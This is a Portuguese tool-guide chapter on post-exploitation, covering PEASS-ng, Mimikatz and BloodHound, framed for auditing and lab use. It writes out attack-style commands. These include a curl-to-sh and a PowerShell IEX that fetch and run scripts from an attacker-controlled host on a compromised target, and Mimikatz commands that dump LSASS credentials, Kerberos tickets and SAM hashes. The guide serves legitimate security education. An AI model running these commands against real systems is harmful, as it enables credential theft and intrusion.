---
description: "Ferramentas para revisar permissões, credenciais e privilégios em Linux, Windows e Active Directory: para que servem e quando usar cada uma."
revisado: 2026-12-22
---

# 6. Pós-Exploração e Escalonamento de Privilégios

Reúne ferramentas que mostram como permissões, configurações e credenciais podem levar a privilégios altos. Equipes de defesa e auditoria as usam para encontrar o que corrigir. PEASS-ng revisa uma máquina Linux ou Windows, Mimikatz demonstra o risco de credenciais na memória e BloodHound mostra as relações do *Active Directory*.

<!-- gerado: tabela -->

| Ferramenta | Para que serve | Destaca-se em | Interface | Licença | No Kali |
| --- | --- | --- | --- | --- | --- |
| [PEASS-ng](#61-peas-suite-linpeas-winpeas) | Listar configurações inseguras que permitem elevar privilégios em Linux e Windows. | Enumerar vetores de escalonamento de privilégios; escopo: sistema operacional local (Linux e Windows) | Terminal | Livre (GPL-2.0 ou posterior, com ressalvas do projeto) | Já vem instalada |
| [Mimikatz](#62-mimikatz) | Demonstrar como credenciais ficam expostas na memória de sistemas Windows. | Demonstrar o risco de credenciais em cache; escopo: memória do LSASS no Windows | Terminal | Livre (CC BY 4.0) | Já vem instalada |
| [BloodHound](#63-bloodhound) | Visualizar em grafos permissões e relações de risco no *Active Directory*. | Encontrar caminhos de ataque até grupos privilegiados; escopo: grafo de relações do *Active Directory* | Web | Livre (Apache-2.0) | [Instalação avulsa](#63-bloodhound) |

<!-- /gerado -->

**Também úteis nesta categoria:** [NetExec](05-exploracao-servicos-bancos-dados.md#54-netexec-nxc), para avaliar credenciais e permissões em redes Windows e *Active Directory*.

## 6.1 PEASS-ng (LinPEAS / WinPEAS) <span class="tool-version">build 2026-12-21</span> { #61-peas-suite-linpeas-winpeas data-toc-label="6.1 PEASS-ng" }

<span class="tool-tag">vulnerabilidades</span> <span class="tool-tag">windows</span> <span class="tool-tag">terminal</span>

**Para que serve:** Listar configurações inseguras que permitem elevar privilégios em Linux e Windows.

| Ficha rápida | |
| --- | --- |
| Destaca-se em | Enumerar vetores de escalonamento de privilégios; escopo: sistema operacional local (Linux e Windows) |
| Interface | Terminal |
| Licença | Livre (GPL-2.0 ou posterior, com ressalvas do projeto) |
| Sistemas | Linux, outros Unix, macOS e Windows |
| No Kali | Já vem instalada (pacote `peass`) |
| Site oficial | [github.com/peass-ng/PEASS-ng](https://github.com/peass-ng/PEASS-ng) |
| Documentação | [README do projeto](https://github.com/peass-ng/PEASS-ng#readme) |

??? info "Como funciona"

    O PEASS-ng (*Privilege Escalation Awesome Scripts Suite*) reúne duas ferramentas de enumeração — LinPEAS (*shell script*, para sistemas Unix-like) e WinPEAS (C#/.NET, com versões em PowerShell e em lote, para Windows) — que procuram, no sistema em que são executadas, configurações que permitem escalonar privilégios.

    Em baixo nível, os *scripts* não exploram vulnerabilidades diretamente; em vez disso, executam centenas de verificações determinísticas e heurísticas (leitura de permissões de arquivos SUID/SGID, análise de tarefas *cron*/*Scheduled Tasks*, enumeração de capacidades do *kernel*, busca por credenciais em arquivos de configuração e histórico de *shell*, verificação de *binários* com permissões de execução elevadas) e correlacionam os achados com bancos de dados conhecidos de técnicas de escalonamento (como o GTFOBins), destacando os resultados por cores (vermelho sobre amarelo para os achados mais prováveis e vermelho para configurações suspeitas).

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Permissões e binários | Encontrar permissões, *capabilities* e arquivos SUID/SGID inseguros no Linux. |
| Credenciais expostas | Localizar senhas em arquivos, históricos, variáveis e memória. |
| Versões vulneráveis | Identificar *kernel* ou sistema com falhas públicas conhecidas. |
| Tarefas, serviços e registro | Encontrar agendamentos, serviços e chaves mal configurados. |
| Saída priorizada | Ver primeiro o que tem mais chance de ser um problema. |

**Escolha quando:** quiser um relatório amplo da configuração de uma máquina.

**Prefira outra quando:** precisar entender as permissões de um domínio inteiro: use o [BloodHound](#63-bloodhound).

**Atenção:** Grande volume de achados; priorize pelos destaques e valide manualmente.

**Sintaxe e Comandos Principais:**

```bash
# Transferência do script para a máquina alvo via servidor HTTP temporário (na máquina atacante)
python3 -m http.server 8080

# Download e execução direta em memória no alvo comprometido (Linux), sem gravação em disco
curl -s http://<seu_ip>:8080/linpeas.sh | sh

# Execução de todas as verificações, com saída em arquivo (-a é mais demorado e ruidoso: também testa senhas comuns nas contas locais)
./linpeas.sh -a > <arquivo>
```

```powershell
# Execução do equivalente Windows (via PowerShell) diretamente em memória
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://<seu_ip>:8080/winPEAS.ps1')"
```

**Exemplo de uso:**

**Situação:** Revisar a configuração de uma máquina Linux do seu laboratório.

```bash
./linpeas.sh > saida_linpeas.txt
```

**O que observar:** As seções do relatório e as cores: os itens em destaque são os primeiros a revisar e corrigir.

**Veja também:** [Nessus](03-analise-vulnerabilidades.md#32-nessus) (alternativa: auditoria autenticada com relatórios) · [SearchSploit](05-exploracao-servicos-bancos-dados.md#52-searchsploit) (complemento: pesquisa *exploits* públicos por versão)

## 6.2 Mimikatz <span class="tool-version">v2.2.0</span> { #62-mimikatz data-toc-label="6.2 Mimikatz" }

<span class="tool-tag">windows</span> <span class="tool-tag">senhas</span> <span class="tool-tag">active-directory</span> <span class="tool-tag">terminal</span>

**Para que serve:** Demonstrar como credenciais ficam expostas na memória de sistemas Windows.

| Ficha rápida | |
| --- | --- |
| Destaca-se em | Demonstrar o risco de credenciais em cache; escopo: memória do LSASS no Windows |
| Interface | Terminal |
| Licença | Livre (CC BY 4.0) |
| Sistemas | Windows |
| No Kali | Já vem instalada (pacote `mimikatz`) |
| Site oficial | [github.com/gentilkiwi/mimikatz](https://github.com/gentilkiwi/mimikatz) |
| Documentação | [Wiki do projeto](https://github.com/gentilkiwi/mimikatz/wiki) |

??? info "Como funciona"

    O Mimikatz, desenvolvido em C por Benjamin Delpy, é uma ferramenta de extração de credenciais que opera através da manipulação direta da memória de processos do sistema Windows, especificamente do processo *Local Security Authority Subsystem Service* (LSASS).

    Em baixo nível, a ferramenta requer privilégios administrativos para abrir um *handle* de acesso ao processo LSASS (via chamadas à API do Windows como OpenProcess e ReadProcessMemory) e realiza a leitura e descriptografia estrutural das regiões de memória onde o sistema operacional armazena, em cache, as credenciais de sessões ativas — incluindo hashes NTLM, tíquetes Kerberos (TGT/TGS) e, em condições específicas (WDigest habilitado), senhas reversivelmente cifradas. Sua funcionalidade mais crítica, o *Pass-the-Hash* e o *Pass-the-Ticket*, permite reutilizar essas credenciais extraídas para autenticação lateral sem jamais conhecer a senha em texto claro do usuário.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Leitura da memória do LSASS | Demonstrar quais credenciais ficam na memória do Windows. |
| Tíquetes Kerberos | Avaliar o risco de reutilização ou falsificação de tíquetes. |
| Bases SAM e NTDS | Mostrar o impacto de um acesso às bases de credenciais locais e do domínio. |
| Proteções do sistema | Avaliar se AMSI e antivírus resistem a tentativas de desativação. |
| *Tokens* de acesso | Entender o risco do uso indevido de *tokens* entre contextos. |

**Escolha quando:** quiser demonstrar, em laboratório, o risco de credenciais na memória.

**Prefira outra quando:** quiser avaliar credenciais em muitas máquinas pela rede: use o [NetExec](05-exploracao-servicos-bancos-dados.md#54-netexec-nxc).

**Atenção:** Requer privilégios administrativos e expõe credenciais reais.

**Sintaxe e Comandos Principais:**

```powershell
# Inicialização da ferramenta (requer execução em contexto administrativo local no Windows)
.\mimikatz.exe
```

```text title="Console do mimikatz"
# Dentro da console: elevação de privilégios para o nível de depuração necessário para acessar o LSASS
privilege::debug

# Extração de todas as credenciais em cache (senhas, hashes NTLM e tíquetes) da memória do LSASS
sekurlsa::logonpasswords

# Extração específica de tíquetes Kerberos armazenados na sessão atual
sekurlsa::tickets /export

# Dump completo do banco SAM local (hashes de contas locais)
lsadump::sam
```

**Exemplo de uso:**

**Situação:** Demonstrar, em uma máquina Windows isolada com contas de teste, quais credenciais ficam na memória.

```text title="Console do mimikatz"
privilege::debug
sekurlsa::logonpasswords
```

**O que observar:** As sessões abertas e os dados guardados de cada conta; com proteções ativas, como o *Credential Guard*, parte deles deixa de aparecer.

**Veja também:** [PEASS-ng](#61-peas-suite-linpeas-winpeas) (alternativa: procura credenciais expostas em arquivos) · [Hashcat](08-criptoanalise-senhas.md#81-hashcat) (complemento: avalia a força dos *hashes*) · [BloodHound](#63-bloodhound) (complemento: mostra relações de risco no domínio)

## 6.3 BloodHound <span class="tool-version">v9.11.2</span> { #63-bloodhound data-toc-label="6.3 BloodHound" }

<span class="tool-tag">active-directory</span> <span class="tool-tag">windows</span> <span class="tool-tag">interface-gráfica</span>

**Para que serve:** Visualizar em grafos permissões e relações de risco no *Active Directory*.

| Ficha rápida | |
| --- | --- |
| Destaca-se em | Encontrar caminhos de ataque até grupos privilegiados; escopo: grafo de relações do *Active Directory* |
| Interface | Web |
| Licença | Livre (Apache-2.0) |
| Sistemas | Linux, Windows e macOS (com Docker) |
| No Kali | Instalação avulsa (pacote `bloodhound`) |
| Site oficial | [github.com/SpecterOps/BloodHound](https://github.com/SpecterOps/BloodHound) |
| Documentação | [bloodhound.specterops.io](https://bloodhound.specterops.io/home) |

!!! info "Instalação avulsa: não vem por padrão no Kali"

    1. Atualize a lista de pacotes e instale:

        ```bash
        sudo apt update
        sudo apt install -y bloodhound
        ```

    2. Inicie o BloodHound. Na primeira vez, o comando também configura o PostgreSQL e o Neo4j:

        ```bash
        sudo bloodhound-start
        ```

    3. Aguarde alguns minutos e acesse `http://localhost:8080` com usuário `admin` e senha `admin`. A troca da senha é pedida no primeiro acesso.

    4. Instale os coletores de dados compatíveis com esta versão:

        ```bash
        sudo apt install -y bloodhound-ce-python sharphound
        ```

    5. Ao terminar, encerre os serviços:

        ```bash
        sudo bloodhound-stop
        ```

    O comando `bloodhound-python`, que já vem no Kali, só é compatível com o BloodHound 4.x.

    Fontes: [kali.org/tools/bloodhound](https://www.kali.org/tools/bloodhound/) e [README do pacote no Kali](https://gitlab.com/kalilinux/packages/bloodhound/-/blob/kali/master/debian/README.Debian).

??? info "Como funciona"

    O BloodHound é uma ferramenta de análise de grafos para ambientes *Active Directory* e Entra ID (antigo Azure AD), composta por um coletor de dados (como o SharpHound) e uma aplicação web que usa o PostgreSQL e o banco de grafos Neo4j.

    Em baixo nível, o coletor enumera o domínio através de consultas LDAP e chamadas de API do Windows (ex: enumeração de sessões via NetSessionEnum, permissões de ACLs via consultas ao *Security Descriptor* de objetos), mapeando relações de confiança complexas — como pertencimento a grupos, permissões delegadas, sessões de logon ativas e privilégios de acesso remoto — que são normalmente invisíveis a uma análise manual.

    A plataforma então aplica a teoria dos grafos para calcular algoritmicamente o *caminho de menor resistência* (*shortest path*) entre um usuário de baixo privilégio comprometido e o objetivo final (tipicamente, o grupo *Domain Admins*), revelando cadeias de ataque não intencionais decorrentes do acúmulo orgânico de permissões ao longo do tempo.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Coleta de dados | Reunir sessões, permissões, grupos e relações de confiança. |
| Grafo do domínio | Ver a estrutura de privilégios do *Active Directory*. |
| Caminhos até privilégios altos | Descobrir relações perigosas e decidir o que corrigir. |
| Configurações de risco | Identificar delegações, ACLs e direitos que podem ser abusados. |
| Consultas Cypher | Responder perguntas específicas sobre o domínio. |

**Escolha quando:** quiser entender permissões e relações de risco no *Active Directory*.

**Prefira outra quando:** só precisar verificar a configuração de uma máquina: use o [PEASS-ng](#61-peas-suite-linpeas-winpeas).

**Atenção:** A coleta enumera o domínio inteiro; os dados coletados são sensíveis.

**Sintaxe e Comandos Principais:**

```bash
# Inicialização do BloodHound e dos bancos de dados (interface em http://localhost:8080)
sudo bloodhound-start

# Encerramento do BloodHound e do Neo4j
sudo bloodhound-stop
```

```powershell
# Coleta de dados no domínio a partir de uma máquina Windows já comprometida (executando o SharpHound.exe)
.\SharpHound.exe -c All
```

```bash
# Coleta remota de dados via Python (bloodhound-ce-python), útil quando não há execução direta em um host Windows
bloodhound-ce-python -u <usuario> -p <senha> -d <dominio> -ns <controlador_de_dominio> -c All
```

**Exemplo de uso:**

**Situação:** Coletar dados de um domínio do seu laboratório com uma conta de teste.

```bash
bloodhound-ce-python -u aluno -p 'SenhaDeTeste' -d lab.example -ns 192.168.56.10 -c All
```

**O que observar:** Os arquivos JSON gerados; ao importá-los na interface, o grafo mostra usuários, grupos e as relações entre eles.

**Veja também:** [NetExec](05-exploracao-servicos-bancos-dados.md#54-netexec-nxc) (complemento: avalia credenciais e permissões na rede) · [Mimikatz](#62-mimikatz) (complemento: mostra o risco de credenciais na memória) · [Impacket](05-exploracao-servicos-bancos-dados.md#55-impacket) (complemento: consulta o *Active Directory* com *scripts*)
